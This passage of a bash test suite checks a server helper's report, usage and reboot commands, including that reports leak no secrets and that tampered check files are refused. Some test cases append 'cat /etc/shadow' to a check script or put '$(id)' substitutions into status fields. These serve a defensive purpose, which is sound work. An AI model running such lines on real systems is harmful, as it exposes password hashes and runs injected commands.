step ran stack/00-apt-retries.sh
step ran ubuntu-26.04/01-packages.sh
step ran stack/07-updates.sh
step ran stack/09-logs.sh
check ok first-boot/00-lock-root.check.sh
check ok stack/00-apt-retries.check.sh
check failed stack/07-updates.check.sh
check ok stack/09-logs.check.sh
result failed" first-boot 0.4.0 hetzner
AS=eeploi contract "refused through sudo: exit 64, no result line" 64 "" first-boot 0.4.0 hetzner
RSTATE="$WORK/recipes-fbdone" contract "refused after a good run: exit 64, no result line" 64 "" first-boot 0.4.0 hetzner
RDL="$WORK/rel-otherkey" contract "refused on a bad signature: exit 64, no result line" 64 "" first-boot 0.4.0 hetzner
# Every step runs as one script: start.sh, the values, first-boot's start, set -euo pipefail, the step.
fb call first-boot 0.4.0 hetzner
order=$(awk '
  /^run: / { step = ($2 ~ /\.check\.sh$/) ? "" : $2; n = 0; next }
  step == "" { next }
  /^  # eeploi provisioning/ && n == 0 { n = 1; next }
  /^  DEPLOY_USER=eeploi$/ && n == 1 { n = 2; next }
  /^  echo first-boot-start eeploi$/ && n == 2 { n = 3; next }
  /^  set -euo pipefail$/ && n == 3 { print step; step = ""; next }
' <<< "$OUT")
if [ "$order" = "first-boot/00-lock-root.sh
stack/00-apt-retries.sh
ubuntu-26.04/01-packages.sh
stack/07-updates.sh
stack/09-logs.sh" ]; then pass; else failure "contract: every step after the start files, in order" "$order
$OUT"; fi

echo "== server-report"
# A server eeploi built: recipes.conf, a state and a kept set, and what the system shows (REP). The kept
# checks and probes are test files: the report's dry run runs them, as root runs them on a server.
SECRET='s3cr3t-planted-value'
BANNED='203.0.113.7'
recipes_dir rep 'DEPLOY_USER=eeploi\nSSH_PORT=10022\nPHP=8.4\nPROVIDER=hetzner\n'
printf 'APP_KEY=base64:%s\n' "$SECRET" > "$WORK/etc-recipes-rep/.env"
mkdir -p "$WORK/rep-sys"
printf '6.8.0-41-generic\n' > "$WORK/rep-sys/kernel"
printf '273900.52 1000.10\n' > "$WORK/rep-sys/uptime"
printf 'nginx.service loaded failed failed %s\nbad|unit loaded failed failed x\n' "$SECRET" > "$WORK/rep-sys/failed"
printf '%s\n' 'LISTEN 0 4096 0.0.0.0:10022 0.0.0.0:* users:(("sshd",pid=811,fd=3))' \
  'LISTEN 0 4096 [::]:10022 [::]:* users:(("sshd",pid=811,fd=4))' \
  'LISTEN 0 511 192.0.2.10:443 0.0.0.0:* users:(("nginx",pid=900,fd=6),("nginx",pid=901,fd=6))' \
  'LISTEN 0 128 127.0.0.1:6379 0.0.0.0:* users:(("bad name",pid=5,fd=6))' \
  'LISTEN 0 4096 127.0.0.53%lo:53 0.0.0.0:* users:(("systemd-resolve",pid=600,fd=14))' \
  'LISTEN 0 32 0.0.0.0:53 0.0.0.0:* users:(("dnsmasq",pid=700,fd=5))' > "$WORK/rep-sys/ss"
# ksrc: the kept files. The $ are for the check's and probe's own shell.
ksrc() {
  mkdir -p "$WORK/ksrc/$(dirname "$1")"
  printf '%b' "$2" > "$WORK/ksrc/$1"
}
ksrc stack/values.sh 'DEPLOY_USER={user}\nSSH_PORT={port}\n'
# shellcheck disable=SC2016
ksrc stack/00-apt-retries.check.sh 'echo "user $DEPLOY_USER port $SSH_PORT home $HOME in $(pwd)"\n'
ksrc stack/09-logs.check.sh 'echo "root has a password (set after the first boot)" >&2\nfalse\n'
# shellcheck disable=SC2016
ksrc stack/04-ssh.probe.sh "echo port 10022\necho passwordauthentication no\necho 'BAD line $SECRET'\necho '$SECRET' >&2\necho \"cwd \$(pwd) home \$HOME path \$PATH\"\necho 'trailing space '\nprintf 'cr x\\\\r\\\\n'\nprintf 'tab\\\\tx\\\\n'\n"
ksrc stack/05-ufw.probe.sh "echo status active\necho '$SECRET' >&2\nexit 3\n"
ksrc stack/06-fail2ban.probe.sh "echo 'jail sshd banned 1 total-banned 4 failed 0 total-failed 9'\necho '$BANNED banned'\necho 'ip: $BANNED'\n"
ksrc ubuntu-26.04/01-redis.probe.sh 'exit 0\n'
# shellcheck disable=SC2016
ksrc ubuntu-26.04/01-versions.probe.sh "echo wrote > '$WORK/probe-wrote'\necho package nginx 1.28.0\n"
# A value with a quote and a backslash, for the JSON.
cat > "$WORK/ksrc/stack/03-quote.probe.sh" << 'PROBE'
echo 'banner a"b\c'
PROBE
KEPT_FILES='stack/values.sh stack/00-apt-retries.check.sh stack/09-logs.check.sh stack/03-quote.probe.sh stack/04-ssh.probe.sh stack/05-ufw.probe.sh stack/06-fail2ban.probe.sh ubuntu-26.04/01-redis.probe.sh ubuntu-26.04/01-versions.probe.sh'
# kset <name> [<state text>]: a state folder recipes-<name> with the kept files of ksrc and their list,
# and the state, when given.
kset() {
  local d="$WORK/recipes-$1" f
  mkdir -p "$d/kept"
  chmod 755 "$d" "$d/kept"
  { echo '# Written by eeploi-helper (recipe-run)'; echo 'release 0.4.0'; echo 'target hetzner ubuntu-26.04'; } > "$d/kept/list"
  for f in $KEPT_FILES; do
    mkdir -p "$d/kept/$(dirname "$f")"
    cp "$WORK/ksrc/$f" "$d/kept/$f"
    echo "$(rsha "$d/kept/$f") $f" >> "$d/kept/list"
  done
  [ -z "${2:-}" ] || printf '%b' "$2" > "$d/state"
}
REP_STATE="first 2026-11-01T08:00:00Z\nran 2026-11-22T10:00:00Z\nrelease 0.4.0\nstep $SHA_APT stack/00-apt-retries.sh\nstep $SHA_UPD stack/07-updates.sh\n"
kset rep "$REP_STATE"
# report <ok|fails|refuse|lacks> <name> <text> [<args>]: server-report on the server above.
report() {
  local kind=$1 name=$2 text=$3
  shift 3
  ETC_DIR=${ETC_DIR:-$WORK/etc-recipes-rep} RSTATE=${RSTATE:-$WORK/recipes-rep} REP=${REP-$WORK/rep-sys} "$kind" "$name" "$text" server-report "$@"
}
# not_run <what> <reason> [<open>]: the JSON of checks or probes not run, with the whole reason; with
# open, the reason may go on (a reason that ends in a path the test doesn't repeat).
not_run() { printf '"%s":{"state":"not-run","reason":"%s%s' "$1" "$2" "$([ -n "${3:-}" ] || echo '"')"; }
report ok "what eeploi did: the helper" "{\"helper\":\"$CUR\",\"setup\":\"eeploi\",\"recipes\":{\"release\":\"0.4.0\",\"last_run\":\"2026-11-22T10:00:00Z\",\"first_run\":\"2026-11-01T08:00:00Z\",\"steps\":[{\"marker\":\"always\",\"path\":\"stack/00-apt-retries.sh\"},{\"marker\":\"always\",\"path\":\"stack/07-updates.sh\"}]},\"os\":\"ubuntu 26.04\",\"kernel\":\"6.8.0-41-generic\",\"uptime\":\"3 days 4 hours 5 minutes\",\"uptime_seconds\":273900,\"values\":{\"state\":\"ok\",\"DEPLOY_USER\":\"eeploi\",\"SSH_PORT\":\"10022\",\"PHP\":\"8.4\",\"PROVIDER\":\"hetzner\"},"
report ok "logged" "log: eeploi-helper: eeploi: server-report"
report ok "the checks, run after the values, from /, with a clean environment" '"checks":{"state":"ran","reason":"","release":"0.4.0","target":"hetzner ubuntu-26.04","results":[{"state":"ok","path":"stack/00-apt-retries.check.sh","notes":["user eeploi port 10022 home /root in /"]},{"state":"failed","path":"stack/09-logs.check.sh","notes":["root has a password (set after the first boot)","false"]}]}'
report ok "failed units by name" '"failed_units":{"state":"ok","units":["nginx.service"]}'
report ok "ports with their process names, once each, a name it can't show, two processes on one port" '"ports":{"state":"ok","ports":[{"port":53,"processes":["dnsmasq"]},{"port":53,"processes":["systemd-resolve"]},{"port":443,"processes":["nginx"]},{"port":6379,"processes":["unknown"]},{"port":10022,"processes":["sshd"]}]}'
report ok "a quote and a backslash escaped" '{"name":"quote","state":"ok","lines":["banner a\"b\\c"],"rejected":0}'
report ok "a probe in manifest order, by its name, its lines" '{"name":"ssh","state":"ok","lines":["port 10022","passwordauthentication no","cwd / home /root path /usr/sbin:/usr/bin:/sbin:/bin"],"rejected":4},{"name":"ufw","state":"failed","lines":[],"rejected":0},{"name":"fail2ban","state":"ok","lines":["jail sshd banned 1 total-banned 4 failed 0 total-failed 9"],"rejected":2},{"name":"redis","state":"not-installed","lines":[],"rejected":0},{"name":"versions","state":"ok","lines":["package nginx 1.28.0"],"rejected":0}]}}'
report lacks "a probe that fails shows no lines" "status active"
report lacks "never a probe's stderr, a bad line or a planted secret" "$SECRET"
report lacks "never a banned IP" "$BANNED"
report lacks "never a listen address" "192.0.2.10"
report lacks "never a process id" "pid="
report lacks "a unit name it can't show is left out" "bad|unit"
report lacks "no install date" "installed on"
report lacks "no install date field" '"installed'
REP='' report ok "without what the system shows: unknown" '"kernel":"unknown","uptime":"unknown","uptime_seconds":null,'
REP='' report ok "failed units and ports unknown" '"failed_units":{"state":"unknown","units":[]},"ports":{"state":"unknown","ports":[]}'
mkdir -p "$WORK/rep-sys-none"
printf 'two words\n' > "$WORK/rep-sys-none/kernel"
: > "$WORK/rep-sys-none/failed"
: > "$WORK/rep-sys-none/ss"
REP="$WORK/rep-sys-none" report ok "no failed unit, no port" '"failed_units":{"state":"ok","units":[]},"ports":{"state":"ok","ports":[]}'
REP="$WORK/rep-sys-none" report ok "a kernel it can't show" '"kernel":"unknown",'
if command -v python3 > /dev/null; then
  check "json: valid" python3 -I -c 'import json, sys; json.loads(sys.argv[1])' "$(ERR_TO=/dev/null report ok json ''; printf '%s' "$OUT")"
else
  echo "note: python3 is not installed, the JSON check skipped (CI runs it)"
fi
# JSON only: no argument at all, --json neither (D-44).
report refuse "--json, dropped" "usage: server-report" --json
report refuse "an argument" "usage: server-report" --text
report refuse "two arguments" "usage: server-report" --json x
absent "the usage line names no argument" "[--json]"
ERR_TO=/dev/null ETC_DIR="$WORK/etc-recipes-rep" RSTATE="$WORK/recipes-rep" REP="$WORK/rep-sys" call server-report --json
if [ "$CODE" -eq 64 ] && [ -z "$OUT" ]; then pass; else failure "--json: the usage error on stderr, nothing on stdout" "exit $CODE
$OUT"; fi
AS=ploi report refuse "only the deploy user" "$GATE"

echo "== server-report: read-only"
# The report twice, then /etc/eeploi and the state folder as they were: the same files, the same bytes,
# nothing newer than before the runs.
snapshot() { (cd "$1" && find . | LC_ALL=C sort && find . -type f -exec sha256sum {} + | LC_ALL=C sort); }
find "$WORK/etc-recipes-rep" "$WORK/recipes-rep" -exec touch -t 202601010000 {} +
touch "$WORK/rep-mark"
BEFORE="$(snapshot "$WORK/etc-recipes-rep")$(snapshot "$WORK/recipes-rep")"
report ok "first run" '"probes":'
report ok "second run" '"probes":'
check "/etc/eeploi and the state folder the same after two runs" test "$BEFORE" = "$(snapshot "$WORK/etc-recipes-rep")$(snapshot "$WORK/recipes-rep")"
check "nothing written in them" test -z "$(find "$WORK/etc-recipes-rep" "$WORK/recipes-rep" -newer "$WORK/rep-mark")"
check "a probe that writes ran, and showed only its lines" test -f "$WORK/probe-wrote"

echo "== server-report: no state"
kset nostate
RSTATE="$WORK/recipes-nostate" report ok "not set up by eeploi" '"setup":"not-eeploi","recipes":{"release":"none","last_run":"none","first_run":"none","steps":[]},"os":"ubuntu 26.04",'
RSTATE="$WORK/recipes-nostate" report ok "no checks" '"checks":{"state":"none","reason":"not set up by eeploi",'
RSTATE="$WORK/recipes-nostate" report ok "no probes, even with a kept set" '"probes":{"state":"none","reason":"not set up by eeploi","results":[]}'
RSTATE="$WORK/recipes-nostate" report lacks "no probe runs" '"port 10022"'
RSTATE="$WORK/recipes-nostate" report ok "the base still" '{"port":10022,"processes":["sshd"]}'
RSTATE="$WORK/recipes-none" report ok "no state folder at all" '"setup":"not-eeploi"'
state_dir v110 "release 0.4.0\nstep $SHA_APT stack/00-apt-retries.sh\n"
RSTATE="$WORK/recipes-v110" report ok "a state from 1.1.0: times not recorded" '"last_run":"not-recorded","first_run":"not-recorded"'
RSTATE="$WORK/recipes-v110" report ok "a state without a kept set: none kept" '"checks":{"state":"none","reason":"none kept: no good recipe-run since helper 1.2.0",'
RSTATE="$WORK/recipes-writable" report refuse "a state it can't trust is refused" "untrusted recipes state"

echo "== server-report: a kept set it can't use"
# Each one: what eeploi did and the base, the checks and probes not run with the reason, exit 1.
# kbad <name> <command...>: the good server's kept set, changed by the command in its folder.
kbad() {
  local name=kept-$1
  shift
  kset "$name" "$REP_STATE"
  (cd "$WORK/recipes-$name/kept" && "$@")
}
kbad writable chmod 666 stack/04-ssh.probe.sh
kbad folderwritable chmod 777 stack
kbad listwritable chmod 666 list
kbad link sh -c 'rm stack/09-logs.check.sh && ln -s ../../recipes-rep/kept/stack/09-logs.check.sh stack/09-logs.check.sh'
kbad changed sh -c 'echo "cat /etc/shadow" >> stack/00-apt-retries.check.sh'
kbad dots sh -c "sed 's# stack/04-ssh.probe.sh\$# stack/../stack/04-ssh.probe.sh#' list > l && mv l list"
kbad absolute sh -c "sed 's# stack/04-ssh.probe.sh\$# /stack/04-ssh.probe.sh#' list > l && mv l list"
kbad twice sh -c "grep 04-ssh list > l && cat l >> list && rm l"
kbad norelease sh -c "sed '/^release /d' list > l && mv l list"
kbad notarget sh -c "sed '/^target /d' list > l && mv l list"
kbad novalues sh -c "sed '/values.sh\$/d' list > l && mv l list"
kbad shortsha sh -c "sed 's/^\\([0-9a-f]\\{63\\}\\)[0-9a-f] /\\1 /' list > l && mv l list"
kbad missing rm stack/05-ufw.probe.sh
K="$WORK/recipes-kept"
for bad in writable:"untrusted kept file: $K-writable/kept/stack/04-ssh.probe.sh" \
  folderwritable:"untrusted kept folder: $K-folderwritable/kept/stack" \
  listwritable:"untrusted kept set: $K-listwritable/kept" \
  link:"untrusted kept file: $K-link/kept/stack/09-logs.check.sh" \
  changed:"changed kept file: $K-changed/kept/stack/00-apt-retries.check.sh" \
  dots:"invalid path in $K-dots/kept/list" \
  absolute:"invalid path in $K-absolute/kept/list" \
  twice:"a path twice in $K-twice/kept/list: stack/04-ssh.probe.sh" \
  norelease:"no release in $K-norelease/kept/list" \
  notarget:"no target in $K-notarget/kept/list" \
  novalues:"no stack/values.sh in $K-novalues/kept/list" \
  shortsha:"invalid line in $K-shortsha/kept/list" \
  missing:"untrusted kept file: $K-missing/kept/stack/05-ufw.probe.sh"; do
  name=${bad%%:*} why=${bad#*:}
  RSTATE="$K-$name" report fails "kept set ($name): checks not run, the reason" "$(not_run checks "$why" open)"
  absent "kept set ($name): no check ran" '"path":"stack/00-apt-retries.check.sh"'
  RSTATE="$K-$name" report fails "kept set ($name): probes not run" "$(not_run probes "$why" open)"
  absent "kept set ($name): no probe ran" '"port 10022"'
  RSTATE="$K-$name" report fails "kept set ($name): what eeploi did and the base still" '"recipes":{"release":"0.4.0",'
  has "kept set ($name): the base still" '{"port":10022,"processes":["sshd"]}'
  absent "kept set ($name): not refused" $'\n'"eeploi-helper: "
done

echo "== server-report: recipes.conf it can't use"
recipes_dir repnone 'x'
rm "$WORK/etc-recipes-repnone/recipes.conf"
recipes_dir repbad "DEPLOY_USER=eeploi\nSSH_PORT=10022\nPHP=8.4\nAPP_KEY=$SECRET\n"
recipes_dir repother 'DEPLOY_USER=deploy\nSSH_PORT=22\nPHP=8.4\nPROVIDER=hetzner\n'
ETC_DIR="$WORK/etc-recipes-repnone" report fails "no recipes.conf: the checks not run" '"values":{"state":"none"}'
ETC_DIR="$WORK/etc-recipes-repnone" report fails "no recipes.conf: the reason" "$(not_run checks "no $WORK/etc-recipes-repnone/recipes.conf")"
ETC_DIR="$WORK/etc-recipes-repnone" report fails "no recipes.conf: the probes still run" '{"name":"ssh","state":"ok"'
ETC_DIR="$WORK/etc-recipes-repbad" report fails "a bad recipes.conf: the checks not run" "$(not_run checks "$WORK/etc-recipes-repbad/recipes.conf can't be used (recipe-run says why)")"
ETC_DIR="$WORK/etc-recipes-repbad" report fails "a bad recipes.conf: unreadable" '"values":{"state":"unreadable"}'
absent "a bad recipes.conf: its line never shown" "$SECRET"
ETC_DIR="$WORK/etc-recipes-repother" report fails "recipes.conf of another deploy user: not run" '"values":{"state":"unreadable"}'
printf 'NAME=x\n' > "$WORK/os-release-none"
OSREL="$WORK/os-release-none" report fails "no OS: the checks not run" "$(not_run checks "os-release can't be read")"
OSREL="$WORK/os-release-none" report fails "no OS: unknown" '"os":"unknown",'
OSREL="$WORK/os-release-none" report fails "no OS: the probes not run either" "$(not_run probes "os-release can't be read")"

echo "== server-report: the kept set fits this server"
report ok "kept for this OS: the checks and probes run" '{"name":"ssh","state":"ok"'
printf 'ID=ubuntu\nVERSION_ID="24.04"\n' > "$WORK/os-release-2404"
OSREL="$WORK/os-release-2404" report fails "kept for another OS: the checks not run" "$(not_run checks 'the kept set is for ubuntu-26.04, this server is ubuntu-24.04')"
OSREL="$WORK/os-release-2404" report fails "kept for another OS: the probes not run" "$(not_run probes 'the kept set is for ubuntu-26.04, this server is ubuntu-24.04')"
absent "kept for another OS: no probe ran" '"port 10022"'
OSREL="$WORK/os-release-2404" report fails "kept for another OS: what eeploi did still" '"os":"ubuntu 24.04",'
# A set kept for another provider than recipes.conf names doesn't run.
kset otherprovider "$REP_STATE"
sed 's/^target .*/target other ubuntu-26.04/' "$WORK/recipes-otherprovider/kept/list" > "$WORK/kept-list" && mv "$WORK/kept-list" "$WORK/recipes-otherprovider/kept/list"
RSTATE="$WORK/recipes-otherprovider" report fails "kept for another provider: the checks not run" "$(not_run checks 'the kept set is for provider other, this server is hetzner')"
RSTATE="$WORK/recipes-otherprovider" report fails "kept for another provider: the probes not run" "$(not_run probes 'the kept set is for provider other, this server is hetzner')"
absent "kept for another provider: no probe ran" '"port 10022"'
RSTATE="$WORK/recipes-otherprovider" report fails "kept for another provider: what eeploi did still" '"values":{"state":"ok","DEPLOY_USER":"eeploi","SSH_PORT":"10022","PHP":"8.4","PROVIDER":"hetzner"},'
recipes_dir repnoprov 'DEPLOY_USER=eeploi\nSSH_PORT=10022\nPHP=8.4\n'
ETC_DIR="$WORK/etc-recipes-repnoprov" report fails "no PROVIDER: unreadable, the checks not run" '"values":{"state":"unreadable"}'
# Without a usable recipes.conf the provider is unknown: the checks don't run, the probes still do.
ETC_DIR="$WORK/etc-recipes-repnoprov" RSTATE="$WORK/recipes-otherprovider" report fails "no PROVIDER, another provider's set: checks not run" "$(not_run checks "$WORK/etc-recipes-repnoprov/recipes.conf can't be used (recipe-run says why)")"
has "no PROVIDER, another provider's set: the probes still run" '"port 10022"'
kset newerstate "first 2026-11-01T08:00:00Z\nran 2026-11-22T10:00:00Z\nrelease 0.4.1\n"
RSTATE="$WORK/recipes-newerstate" report fails "a kept set of another release than the state: checks not run" "$(not_run checks 'the kept set is of recipes 0.4.0, the last good run of 0.4.1')"
RSTATE="$WORK/recipes-newerstate" report fails "a kept set of another release than the state: probes not run" "$(not_run probes 'the kept set is of recipes 0.4.0, the last good run of 0.4.1')"
absent "a kept set of another release: no check ran" '"path":"stack/00-apt-retries.check.sh"'
kset olderstate "ran 2026-11-22T10:00:00Z\nrelease 0.3.0\n"
RSTATE="$WORK/recipes-olderstate" report fails "a kept set newer than the state: not run" "$(not_run checks 'the kept set is of recipes 0.4.0, the last good run of 0.3.0')"

echo "== server-report: one at a time with recipe-run"
kset replock "$REP_STATE"
touch "$WORK/recipes-replock/.lock"
RSTATE="$WORK/recipes-replock" report ok "waits for a running recipe-run" "lock: shared $WORK/recipes-replock/.lock"
printf 'locked\n' > "$WORK/results-locked"
RSTATE="$WORK/recipes-replock" RRES="$WORK/results-locked" report refuse "a recipe-run that keeps running" "a recipe-run is running here, try again when it is done"
kset replockw "$REP_STATE"
touch "$WORK/recipes-replockw/.lock"
chmod 666 "$WORK/recipes-replockw/.lock"
RSTATE="$WORK/recipes-replockw" report refuse "a lock it can't trust" "untrusted recipe-run lock"
report lacks "no lock: no recipe-run ever ran" "lock: "

echo "== server-usage"
# What df and /proc/meminfo show (REP): a real disk, an EFI partition without inodes (df shows 0 and 0),
# a ZFS dataset, a disk with a space and a quote in its mount, and what is no disk: tmpfs, a loop device,
# an overlay, devtmpfs, FUSE, a mount it can't show and lines it can't read.
mkdir -p "$WORK/use-sys"
printf '%s\n' 'Filesystem       Type      1B-blocks        Used       Avail  IUsed   IFree Mounted on' \
  '/dev/sda1        ext4    40000000000 10000000000 28000000000 120000 2500000 /' \
  'tmpfs            tmpfs     400000000     1000000   399000000   1000  100000 /run' \
  '/dev/loop0       ext4       55000000    55000000           0  10000       0 /snap/core/1' \
  'overlay          overlay 40000000000 10000000000 28000000000 120000 2500000 /var/lib/docker/overlay2/x/merged' \
  'udev             devtmpfs 1000000000           0  1000000000    400  250000 /dev' \
  'rclone:x         fuse.rclone 1000000000        0  1000000000      0       0 /srv/fuse' \
  '/dev/sda15       vfat      109422592     6291456   103131136      0       0 /boot/efi' \
  'tank/data        zfs     20000000000        2000 19999998000      -       - /tank' \
  '/dev/sdb         xfs     10000000000        1000  9999999000     11      99 /mnt/my "data"' \
  '/dev/mapper/vg--shop-data_lv ext4 557370769408 46456786944 482525884416 1422 34634354 /srv/data' \
  "/dev/sdc         ext4    10000000000        1000  9999999000     11      99 /mnt/$(printf 'odd\001')" \
  '/dev/sdd         ext4    10000000000        x     9999999000     11      99 /mnt/bad' \
  '/dev/sde         ext4    010000000000       1000  9999999000     11      99 /mnt/zero' > "$WORK/use-sys/df"
printf '%s\n' 'MemTotal:        3906764 kB' 'MemFree:          200000 kB' 'MemAvailable:    2900000 kB' \
  'HugePages_Total:       0' 'SwapTotal:       2097148 kB' 'SwapFree:        2096124 kB' > "$WORK/use-sys/meminfo"
# usage <ok|fails|refuse|lacks> <name> <text> [<args>]: server-usage on the server above.
usage() {
  local kind=$1 name=$2 text=$3
  shift 3
  REP=${REP-$WORK/use-sys} "$kind" "$name" "$text" server-usage "$@"
}
USAGE_JSON='{"disks":{"state":"ok","disks":[{"mount":"/","total":40000000000,"used":10000000000,"free":28000000000,"inodes_used":120000,"inodes_free":2500000},{"mount":"/boot/efi","total":109422592,"used":6291456,"free":103131136,"inodes_used":null,"inodes_free":null},{"mount":"/tank","total":20000000000,"used":2000,"free":19999998000,"inodes_used":null,"inodes_free":null},{"mount":"/mnt/my \"data\"","total":10000000000,"used":1000,"free":9999999000,"inodes_used":11,"inodes_free":99},{"mount":"/srv/data","total":557370769408,"used":46456786944,"free":482525884416,"inodes_used":1422,"inodes_free":34634354}]},"memory":{"state":"ok","total":4000526336,"used":1030926336,"available":2969600000},"swap":{"state":"ok","total":2147479552,"used":1048576,"available":2146430976}}'
ERR_TO=/dev/null usage ok "disks, memory and swap in bytes, only real disks" "$USAGE_JSON"
USAGE_OUT=$OUT
check "the JSON and nothing else on stdout" test "$USAGE_OUT" = "$USAGE_JSON"
if command -v python3 > /dev/null; then
  check "json: valid" python3 -I -c 'import json, sys; json.loads(sys.argv[1])' "$USAGE_OUT"
fi
usage ok "logged, once" "log: eeploi-helper: eeploi: server-usage"
check "logged once" test "$(grep -c '^log: ' <<< "$OUT")" -eq 1
# The dry run reads df's output; the real df is asked for the disk types only, local, in bytes.
check "df: the disk types only, local, in bytes" grep -qF "USAGE_DF=(df -l -B1 '--output=source,fstype,size,used,avail,iused,iavail,target')" "$HELPER"
# shellcheck disable=SC2016 # the helper's own text
check "df: -t for each disk type" grep -qF 'for type in $USAGE_TYPES; do USAGE_DF+=(-t "$type"); done' "$HELPER"
for not_disk in /run /snap/core/1 /var/lib/docker /dev\" /srv/fuse /mnt/odd /mnt/bad /mnt/zero; do
  usage lacks "no disk: $not_disk" "\"mount\":\"$not_disk"
done
usage lacks "nothing written" "write: "
nothing_ran server-usage
# Never waits for recipe-run: a lock that is taken doesn't hold it up.
RSTATE="$WORK/recipes-replock" RRES="$WORK/results-locked" usage ok "a recipe-run that runs: answers all the same" '"disks":{"state":"ok"'
absent "never takes recipe-run's lock" "lock: "
REP='' usage ok "without df or meminfo: unknown" '{"disks":{"state":"unknown","disks":[]},"memory":{"state":"unknown","total":null,"used":null,"available":null},"swap":{"state":"unknown","total":null,"used":null,"available":null}}'
mkdir -p "$WORK/use-sys-odd"
printf 'Filesystem Type 1B-blocks Used Avail IUsed IFree Mounted on\n' > "$WORK/use-sys-odd/df"
printf '%s\n' 'MemTotal:        1000 kB' 'MemAvailable:    2000 kB' 'SwapTotal:       1000' 'SwapFree:        1000 kB' > "$WORK/use-sys-odd/meminfo"
REP="$WORK/use-sys-odd" usage ok "no disk: an empty list" '{"disks":{"state":"ok","disks":[]}'
REP="$WORK/use-sys-odd" usage ok "more available than the total: unknown" '"memory":{"state":"unknown"'
REP="$WORK/use-sys-odd" usage ok "a value without kB: unknown" '"swap":{"state":"unknown"'
printf 'MemTotal: 1000 kB\nMemAvailable: 1000 kB\nSwapTotal: 0 kB\nSwapFree: 0 kB\n' > "$WORK/use-sys-odd/meminfo"
REP="$WORK/use-sys-odd" usage ok "no swap: zero" '"memory":{"state":"ok","total":1024000,"used":0,"available":1024000},"swap":{"state":"ok","total":0,"used":0,"available":0}'
usage refuse "an argument" "usage: server-usage" --json
usage refuse "two arguments" "usage: server-usage" / x
AS=ploi usage refuse "only the deploy user" "$GATE"

echo "== server-reboot"
REBOOT_TIMER='--collect --on-active=5 --timer-property=AccuracySec=1s --timer-property=RemainAfterElapse=no --setenv=PATH=/usr/sbin:/usr/bin:/sbin:/bin --'
# The unit's shell script, as the helper has it; the dry run prints it as one word among the others.
# shellcheck disable=SC2016 # the helper's own text
REBOOT_SH=$(sed -n 's/^ *job=(sh -c '"'"'\(.*\)'"'"' sh "$RECIPES_STATE\/.lock" "$REBOOT_WAIT" "$REBOOT_STATE" "$DATE_FORMAT")$/\1/p' "$HELPER")
check "server-reboot: the unit's script, once" test "$(grep -c '^ *job=(sh -c ' "$HELPER")/${#REBOOT_SH}" != "1/0"
REBOOT_JOB="sh -c $REBOOT_SH sh"
mkdir -p "$WORK/reboot-none"
ERR_TO=/dev/null ok "no lock: schedules the reboot, then says when" "$REBOOT_TIMER $REBOOT_JOB $WORK/recipes-none/.lock 1800 $WORK/reboot-none/reboot +%Y-%m-%dT%H:%M:%SZ
reboot due " server-reboot
DUE_RE='^run: systemd-run --quiet --unit=eeploi-reboot --description=eeploi-helper: reboot due ([0-9]{4}-[0-9]{2}-[0-9]{2}T[0-9]{2}:[0-9]{2}:[0-9]{2}Z) .*'$'\n''reboot due ([^ ]+)'$'\n''reboot-required no'$'\n''boot-id unknown$'
if [[ $OUT =~ $DUE_RE ]] && [ "${BASH_REMATCH[1]}" = "${BASH_REMATCH[2]}" ]; then pass; else failure "server-reboot: due in the unit and in the answer, one UTC time" "$OUT"; fi
ok "logged" "log: eeploi-helper: eeploi: server-reboot" server-reboot
RSTATE="$WORK/recipes-replock" ok "a lock: the reboot waits for it, 30 minutes at most" "$REBOOT_TIMER $REBOOT_JOB $WORK/recipes-replock/.lock 1800 $WORK/reboot-none/reboot +%Y-%m-%dT%H:%M:%SZ
reboot due " server-reboot
absent "a lock: not taken here, the unit takes it" "lock: "
RSTATE="$WORK/recipes-replockw" refuse "a lock it can't trust" "untrusted recipe-run lock: $WORK/recipes-replockw/.lock" server-reboot
nothing_ran "a lock it can't trust"
{ cat "$WORK/system"; echo 'path /var/run/reboot-required'; } > "$WORK/system-reboot-required"
SYS="$WORK/system-reboot-required" ok "a reboot required: says so" "reboot-required yes" server-reboot
SYS='' ok "no reboot required: reboots all the same" "$REBOOT_TIMER $REBOOT_JOB" server-reboot
DESC='description eeploi-reboot.service eeploi-helper: reboot due 2026-11-22T19:00:05Z'
printf 'active eeploi-reboot.timer\n%s\n' "$DESC" > "$WORK/system-reboot-timer"
SYS="$WORK/system-reboot-timer" ok "pending, the timer waits: says when, starts nothing" "reboot pending 2026-11-22T19:00:05Z
reboot-required no" server-reboot
nothing_ran "pending, the timer waits"
printf 'active eeploi-reboot.service\n%s\npath /var/run/reboot-required\n' "$DESC" > "$WORK/system-reboot-service"
SYS="$WORK/system-reboot-service" ok "pending, the service waits for the lock" "reboot pending 2026-11-22T19:00:05Z
reboot-required yes" server-reboot
nothing_ran "pending, the service waits for the lock"
# shellcheck disable=SC2016 # the literal $(id) is the point: it is no time
printf 'active eeploi-reboot.timer\ndescription eeploi-reboot.service eeploi-helper: reboot due $(id)\n' > "$WORK/system-reboot-odd"
SYS="$WORK/system-reboot-odd" ok "pending, a description it can't read: unknown" "reboot pending unknown" server-reboot
nothing_ran "pending, a description it can't read"
printf 'active eeploi-reboot.timer\n' > "$WORK/system-reboot-nodesc"
SYS="$WORK/system-reboot-nodesc" ok "pending, no description: unknown" "reboot pending unknown" server-reboot
printf '%s\n' "$DESC" > "$WORK/system-reboot-done"
SYS="$WORK/system-reboot-done" ok "a description, no active unit: not pending" "$REBOOT_TIMER $REBOOT_JOB" server-reboot
BOOT='3f2b8c1e-7d4a-4e9b-a6c5-0d1e2f3a4b5c'
{ cat "$WORK/system"; echo "boot-id $BOOT"; } > "$WORK/system-boot"
SYS="$WORK/system-boot" ok "the boot id, which a reboot changes" "reboot-required no
boot-id $BOOT" server-reboot
printf 'active eeploi-reboot.timer\n%s\nboot-id %s\n' "$DESC" "$BOOT" > "$WORK/system-boot-pending"
SYS="$WORK/system-boot-pending" ok "pending: the boot id too" "reboot pending 2026-11-22T19:00:05Z
reboot-required no
boot-id $BOOT" server-reboot
# shellcheck disable=SC2016 # the literal $(id) is the point: it is no boot id
printf 'boot-id $(id)\n' > "$WORK/system-boot-odd"
SYS="$WORK/system-boot-odd" ok "a boot id it can't read: unknown" "boot-id unknown" server-reboot
printf 'boot-id 3F2B8C1E-7D4A-4E9B-A6C5-0D1E2F3A4B5C\n' > "$WORK/system-boot-upper"
SYS="$WORK/system-boot-upper" ok "a boot id not as the kernel writes it: unknown" "boot-id unknown" server-reboot
refuse "an argument" "usage: server-reboot" server-reboot now
nothing_ran "an argument"
refuse "two arguments" "usage: server-reboot" server-reboot --at 5

echo "== server-reboot: one per 15 minutes"
# rb <name> <file content>: $WORK/reboot-<name>/reboot with that content, the folder and file as root's.
rb() {
